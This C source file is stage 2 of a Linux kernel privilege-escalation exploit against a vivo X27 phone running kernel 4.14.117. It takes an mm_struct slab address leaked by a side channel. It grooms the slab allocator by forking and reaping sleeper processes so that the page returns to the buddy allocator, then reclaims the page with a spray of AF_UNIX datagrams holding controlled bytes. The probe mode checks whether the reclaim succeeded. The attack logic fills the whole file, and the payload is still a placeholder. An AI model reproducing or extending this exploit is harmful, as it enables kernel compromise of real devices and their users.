/* x27_reclaim.c — vivo X27 (4.14.117) stage 2:
 *   mm_struct slab page (leaked by KernelSnitch) -> controlled kmalloc-4096
 *   page S via 3776-byte AF_UNIX SOCK_DGRAM skb payloads.
 *
 * Why this shape (static evidence on this vmlinux):
 *   - mm_cachep: "mm_struct", 0x370, SLAB_HWCACHE_ALIGN -> stride 0x380,
 *     order-3 slab (0x8000) with 36 objects (proc_caches_init disasm).
 *   - X27 has NO /proc/slabinfo and /sys/kernel/slab is unreadable, so HLK's
 *     boundary/seed slabinfo groom is unavailable.  We use a statistical
 *     groom instead: fork (pre+post)*36 sleeper children so whole order-3
 *     slabs are ours, leak one child's mm with KernelSnitch, then kill+reap
 *     all sleepers -> empty slabs are discarded to buddy.
 *   - buddy free_list is LIFO on X27: free_one_page's add_to_free_list is
 *     list_add(&page->lru, &area->free_list[mt]) (disasm: head->next
 *     rewrite), and __rmqueue_smallest takes list_first_entry.  So the
 *     just-freed order-3 blocks sit at the head and are the first handed
 *     out to the next order-3 allocations.
 *   - kmalloc-4096 is order-3 with 8 objects per slab (size 4096,
 *     min_objects capped by slub_max_order=3).  A 3776-byte dgram payload +
 *     0x140 skb_shared_info == exactly one 4096-byte object, so each dgram
 *     fills one page of a fresh order-3 slab with our bytes at offsets
 *     [0, 0xEC0).
 *
 * The payload written here is only a placeholder (zero page + magic at
 * 0x300); the real fake-lock / fake-waiter layout comes in stage 3.
 *
 * Usage: x27_reclaim [--pre-slabs N] [--post-slabs N] [--burst-socks N]
 *                    [--spray-socks N] [--probe] [--no-spray]
 *                    [--threads N] [--scan N] [--repeats N]
 *                    [--leak-cpu N] [--parent-cpu N] [--brute-threads N]
 */
#include "x27_ks.h"

#include <fcntl.h>
#include <signal.h>
#include <sys/prctl.h>
#include <sys/resource.h>
#include <sys/socket.h>
#include <sys/un.h>

#define SPRAY_LEN       3776
#define RC_MAGIC_OFF    0x300
#define RC_MAGIC_VAL    0x5332583237583337ull /* "S2X27X3" */
#define RC_MAX_PIDS     4096
#define RC_MAX_SOCKS    512

static int g_pre_slabs = 16;
static int g_post_slabs = 3;
static int g_burst_socks = 256;
static int g_spray_socks = 64;
static int g_do_probe = 0;
static int g_do_spray = 1;
static int g_parent_cpu = 3;
static int g_max_dgrams = 1536;
static int g_probe_warm = 0;

static int g_bv[RC_MAX_SOCKS][2]; /* burst: exactly 1 dgram each */
static int g_sv[RC_MAX_SOCKS][2]; /* spray: many dgrams each */
static int g_burst_sent, g_spray_sent;

static uint64_t now_ms(void) {
    struct timespec t;
    clock_gettime(CLOCK_MONOTONIC, &t);
    return (uint64_t)t.tv_sec * 1000ull + (uint64_t)t.tv_nsec / 1000000ull;
}

static pid_t fork_sleeper(void) {
    pid_t p = fork();
    if (p == 0) {
        prctl(PR_SET_PDEATHSIG, SIGKILL, 0, 0, 0);
        if (getppid() == 1) _exit(0);
        pin_cpu(g_parent_cpu); /* exit/free mm on the controlled CPU */
        for (;;) pause();
    }
    return p;
}

/* Sequential kill+reap in fork order: children in the same mm slab are
 * consecutive fork indices, so this frees slabs one at a time (first free
 * freezes the slab onto this CPU's cpu_partial list; a drain at pobjects>13
 * moves S's slab to the node partial list while it still has inuse objects). */
static void kill_reap_seq(pid_t *ps, int n) {
    for (int i = 0; i < n; i++) {
        if (ps[i] <= 0) continue;
        kill(ps[i], SIGKILL);
        waitpid(ps[i], NULL, 0);
        ps[i] = -1;
    }
}
static void kill_reap_all(pid_t *ps, int n) {
    for (int i = 0; i < n; i++)
        if (ps[i] > 0) kill(ps[i], SIGKILL);
    for (int i = 0; i < n; i++)
        if (ps[i] > 0) { waitpid(ps[i], NULL, 0); ps[i] = -1; }
}

static void build_payload(uint8_t *pg, uint64_t S) {
    memset(pg, 0, SPRAY_LEN);
    *(uint64_t *)(pg + RC_MAGIC_OFF) = RC_MAGIC_VAL;
    *(uint64_t *)(pg + RC_MAGIC_OFF + 8) = S;
    (void)S;
}

int main(int argc, char **argv) {
    for (int i = 1; i < argc; i++) {
        if (!strcmp(argv[i], "--pre-slabs") && i + 1 < argc) g_pre_slabs = atoi(argv[++i]);
        else if (!strcmp(argv[i], "--post-slabs") && i + 1 < argc) g_post_slabs = atoi(argv[++i]);
        else if (!strcmp(argv[i], "--burst-socks") && i + 1 < argc) g_burst_socks = atoi(argv[++i]);
        else if (!strcmp(argv[i], "--spray-socks") && i + 1 < argc) g_spray_socks = atoi(argv[++i]);
        else if (!strcmp(argv[i], "--probe")) g_do_probe = 1;
        else if (!strcmp(argv[i], "--no-spray")) g_do_spray = 0;
        else if (!strcmp(argv[i], "--threads") && i + 1 < argc) g_threads = atoi(argv[++i]);
        else if (!strcmp(argv[i], "--scan") && i + 1 < argc) g_scan = atoi(argv[++i]);
        else if (!strcmp(argv[i], "--repeats") && i + 1 < argc) g_repeats = atoi(argv[++i]);
        else if (!strcmp(argv[i], "--brute-threads") && i + 1 < argc) g_brute_threads = atoi(argv[++i]);
        else if (!strcmp(argv[i], "--leak-cpu") && i + 1 < argc) g_cpu = atoi(argv[++i]);
        else if (!strcmp(argv[i], "--parent-cpu") && i + 1 < argc) g_parent_cpu = atoi(argv[++i]);
        else if (!strcmp(argv[i], "--max-dgrams") && i + 1 < argc) g_max_dgrams = atoi(argv[++i]);
        else if (!strcmp(argv[i], "--probe-warm") && i + 1 < argc) g_probe_warm = atoi(argv[++i]);
        else {
            printf("usage: %s [--pre-slabs N] [--post-slabs N] [--burst-socks N]"
                   " [--spray-socks N] [--probe] [--no-spray] [--threads N]"
                   " [--scan N] [--repeats N] [--leak-cpu N] [--parent-cpu N]\n", argv[0]);
            return 2;
        }
    }
    if (g_burst_socks < 0 || g_burst_socks > RC_MAX_SOCKS) g_burst_socks = 256;
    if (g_spray_socks < 0 || g_spray_socks > RC_MAX_SOCKS) g_spray_socks = 64;
    if (g_pre_slabs < 1) g_pre_slabs = 16;
    if (g_post_slabs < 1) g_post_slabs = 3;

    struct rlimit rl;
    if (getrlimit(RLIMIT_NOFILE, &rl) == 0) {
        rl.rlim_cur = rl.rlim_max;
        setrlimit(RLIMIT_NOFILE, &rl);
    }
    pin_cpu(g_parent_cpu);
    uint64_t t0 = now_ms();
    printf("[rc] x27 reclaim: pre=%d slabs post=%d slabs burst=%d spray=%d probe=%d parent_cpu=%d leak_cpu=%d\n",
           g_pre_slabs, g_post_slabs, g_burst_socks, g_spray_socks, g_do_probe,
           g_parent_cpu, g_cpu);
    fflush(stdout);

    struct ks_out *o = mmap(NULL, 4096, PROT_READ | PROT_WRITE,
                            MAP_SHARED | MAP_ANONYMOUS, -1, 0);
    if (o == MAP_FAILED) { printf("[rc] mmap out failed\n"); return 1; }
    memset(o, 0, 4096);

    /* ---- 1. pre sleepers (fill whole order-3 mm slabs) ---------------- */
    pid_t pids[RC_MAX_PIDS];
    int npids = 0;
    int pre_n = g_pre_slabs * (int)MM_OBJS;
    int post_n = g_post_slabs * (int)MM_OBJS;
    for (int i = 0; i < pre_n && npids < RC_MAX_PIDS; i++) {
        pid_t p = fork_sleeper();
        if (p <= 0) { printf("[rc] fork pre failed at %d errno=%d\n", i, errno); break; }
        pids[npids++] = p;
    }
    printf("[rc] pre sleepers=%d t=%llums\n", npids, (unsigned long long)(now_ms() - t0));
    fflush(stdout);

    /* ---- 2. leak child: its own mm is what KernelSnitch leaks --------- */
    pid_t leak = fork();
    if (leak == 0) {
        ks_worker(o);
        /* Free the mm on the parent's CPU so its slab freezes onto the same
           per-CPU cpu_partial list as all sleeper frees. */
        pin_cpu(g_parent_cpu);
        _exit(0);
    }
    if (leak <= 0) { printf("[rc] fork leak failed\n"); kill_reap_all(pids, npids); return 1; }

    /* ---- 3. post sleepers: fill the leak child's slab ----------------- */
    int post_start = npids;
    for (int i = 0; i < post_n && npids < RC_MAX_PIDS; i++) {
        pid_t p = fork_sleeper();
        if (p <= 0) { printf("[rc] fork post failed at %d errno=%d\n", i, errno); break; }
        pids[npids++] = p;
    }
    printf("[rc] post sleepers=%d total=%d t=%llums\n", npids - post_start, npids,
           (unsigned long long)(now_ms() - t0));
    fflush(stdout);

    /* ---- 4. wait leak result ------------------------------------------ */
    int lw = 0;
    while (!o->done && lw++ < 180000) usleep(1000);
    waitpid(leak, NULL, 0);
    uint64_t mm = o->mm;
    printf("[rc] leak done=%d mm=%#llx page_base=%#llx ncons=%d model_ok=%d t=%llums\n",
           o->done, (unsigned long long)mm,
           (unsigned long long)(mm & ~(SLAB_BYTES - 1)), o->ncons, o->model_ok,
           (unsigned long long)(now_ms() - t0));
    if (!mm || o->model_ok != 1) {
        printf("[rc] leak failed/rejected -> abort\n");
        kill_reap_all(pids, npids);
        return 1;
    }
    uint64_t S = mm & ~(SLAB_BYTES - 1);
    uint64_t mm_off = mm & (SLAB_BYTES - 1);
    printf("[rc] S=%#llx mm_off=%#llx (obj #%llu of %d, stride %#llx)\n",
           (unsigned long long)S, (unsigned long long)mm_off,
           (unsigned long long)(mm_off / MM_STRIDE), (int)MM_OBJS,
           (unsigned long long)MM_STRIDE);

    /* ---- 5. sockets BEFORE freeing (socket allocs can't steal S) ------ */
    for (int i = 0; i < g_burst_socks; i++) {
        if (socketpair(AF_UNIX, SOCK_DGRAM | SOCK_CLOEXEC, 0, g_bv[i]) < 0) {
            printf("[rc] burst socketpair %d failed errno=%d\n", i, errno);
            g_burst_socks = i; break;
        }
        int bufsz = 8 << 20;
        setsockopt(g_bv[i][0], SOL_SOCKET, SO_SNDBUF, &bufsz, sizeof bufsz);
        setsockopt(g_bv[i][1], SOL_SOCKET, SO_RCVBUF, &bufsz, sizeof bufsz);
    }
    for (int i = 0; i < g_spray_socks; i++) {
        if (socketpair(AF_UNIX, SOCK_DGRAM | SOCK_CLOEXEC, 0, g_sv[i]) < 0) {
            printf("[rc] spray socketpair %d failed errno=%d\n", i, errno);
            g_spray_socks = i; break;
        }
        int bufsz = 8 << 20;
        setsockopt(g_sv[i][0], SOL_SOCKET, SO_SNDBUF, &bufsz, sizeof bufsz);
        setsockopt(g_sv[i][1], SOL_SOCKET, SO_RCVBUF, &bufsz, sizeof bufsz);
    }
    uint8_t *payload = malloc(SPRAY_LEN);
    if (!payload) { kill_reap_all(pids, npids); return 1; }
    build_payload(payload, S);
    printf("[rc] sockets ready burst=%d spray=%d t=%llums\n",
           g_burst_socks, g_spray_socks, (unsigned long long)(now_ms() - t0));
    fflush(stdout);

    /* ---- 6. free sleeper mm_structs in two waves -----------------------
     * Wave 1 (pre children, fork order): each full slab freezes onto the CPU3
     * cpu_partial list; once pobjects > 13 the list is drained and S's slab
     * (frozen first by the leak child's exit, still holding post children)
     * moves to the node partial list unfrozen.
     * Wave 2 (post children): frees S's remaining objects; the last free on
     * the node-partial slab sees nr_partial >= min_partial -> discard_slab
     * -> S returns to buddy (LIFO head). */
    uint64_t tfree = now_ms();
    int pre_n_actual = post_start;
    kill_reap_seq(pids, pre_n_actual);
    printf("[rc] wave1 (pre) reaped %d t=%llums (%llums)\n", pre_n_actual,
           (unsigned long long)(now_ms() - t0),
           (unsigned long long)(now_ms() - tfree));
    fflush(stdout);
    kill_reap_seq(pids + pre_n_actual, npids - pre_n_actual);
    printf("[rc] wave2 (post) reaped %d t=%llums (kill+reap %llums)\n",
           npids - pre_n_actual, (unsigned long long)(now_ms() - t0),
           (unsigned long long)(now_ms() - tfree));
    fflush(stdout);

    /* ---- 7. spray 3776B dgrams -> kmalloc-4096 order-3 slabs ---------- */
    if (g_do_spray) {
        uint64_t ts = now_ms();
        if (g_max_dgrams < 1) g_max_dgrams = 1;
        for (int i = 0; i < g_burst_socks && g_burst_sent < g_max_dgrams; i++) {
            if (send(g_bv[i][0], payload, SPRAY_LEN, MSG_DONTWAIT) == (ssize_t)SPRAY_LEN)
                g_burst_sent++;
        }
        for (int i = 0; i < g_spray_socks && g_burst_sent + g_spray_sent < g_max_dgrams; i++) {
            for (int k = 0; k < 4096 && g_burst_sent + g_spray_sent < g_max_dgrams; k++) {
                if (send(g_sv[i][0], payload, SPRAY_LEN, MSG_DONTWAIT) != (ssize_t)SPRAY_LEN)
                    break;
                g_spray_sent++;
            }
        }
        printf("[rc] spray sent burst=%d spray=%d total=%d (%d order-3 slabs) in %llums t=%llums\n",
               g_burst_sent, g_spray_sent, g_burst_sent + g_spray_sent,
               (g_burst_sent + g_spray_sent) / 8,
               (unsigned long long)(now_ms() - ts),
               (unsigned long long)(now_ms() - t0));
        fflush(stdout);
    }

    /* ---- 8. optional probe: new mm slab must NOT be S anymore --------- */
    if (g_do_probe) {
        int did_probe = 0;
        /* optional warm-up: fork K sleepers so the probe child's mm slab is
           the (K/36 + 1)-th slab handed out after wave2.  K must be large
           enough to burn the active slab's leftover freelist AND all node
           partial slabs (~34 + 215 objects), otherwise the probe just takes
           a leftover slot and the test is meaningless. */
        if (g_probe_warm > 0) {
            did_probe = 1;
            pid_t *wp = calloc((size_t)g_probe_warm, sizeof(pid_t));
            int nw = 0;
            for (int i = 0; i < g_probe_warm; i++) {
                pid_t p = fork_sleeper();
                if (p <= 0) break;
                wp[nw++] = p;
            }
            printf("[rc] probe warm forked=%d t=%llums\n", nw,
                   (unsigned long long)(now_ms() - t0));
            fflush(stdout);
            /* keep them alive while the probe leaks; kill afterwards */
            struct ks_out *po = mmap(NULL, 4096, PROT_READ | PROT_WRITE,
                                     MAP_SHARED | MAP_ANONYMOUS, -1, 0);
            if (po != MAP_FAILED) {
                memset(po, 0, 4096);
                pid_t pr = fork();
                if (pr == 0) { ks_worker(po); pin_cpu(g_parent_cpu); _exit(0); }
                int gw = 0;
                while (!po->done && gw++ < 180000) usleep(1000);
                waitpid(pr, NULL, 0);
                uint64_t pmm = po->mm, pslab = pmm & ~(SLAB_BYTES - 1);
                printf("[rc] probe(warm=%d) mm=%#llx slab=%#llx done=%d model_ok=%d -> %s\n",
                       g_probe_warm, (unsigned long long)pmm, (unsigned long long)pslab,
                       po->done, po->model_ok,
                       (pmm && pslab == S) ? "S_IS_NEW_MM_SLAB (S was discarded to buddy head!)"
                                           : "not_S");
            }
            kill_reap_all(wp, nw);
            free(wp);
        }
        if (!did_probe) {
        struct ks_out *po = mmap(NULL, 4096, PROT_READ | PROT_WRITE,
                                 MAP_SHARED | MAP_ANONYMOUS, -1, 0);
        if (po != MAP_FAILED) {
            memset(po, 0, 4096);
            pid_t pr = fork();
            if (pr == 0) { ks_worker(po); pin_cpu(g_parent_cpu); _exit(0); }
            int gw = 0;
            while (!po->done && gw++ < 180000) usleep(1000);
            waitpid(pr, NULL, 0);
            uint64_t pmm = po->mm, pslab = pmm & ~(SLAB_BYTES - 1);
            printf("[rc] probe mm=%#llx slab=%#llx done=%d model_ok=%d -> %s\n",
                   (unsigned long long)pmm, (unsigned long long)pslab,
                   po->done, po->model_ok,
                   (pmm && pslab == S) ? "S_STILL_FREE (BAD: spray missed S)"
                                       : "S_CONSUMED (good: new mm slab != S)");
        }
        }
    }

    printf("[rc] DONE t=%llums (exiting frees queued dgrams)\n",
           (unsigned long long)(now_ms() - t0));
    return 0;
}
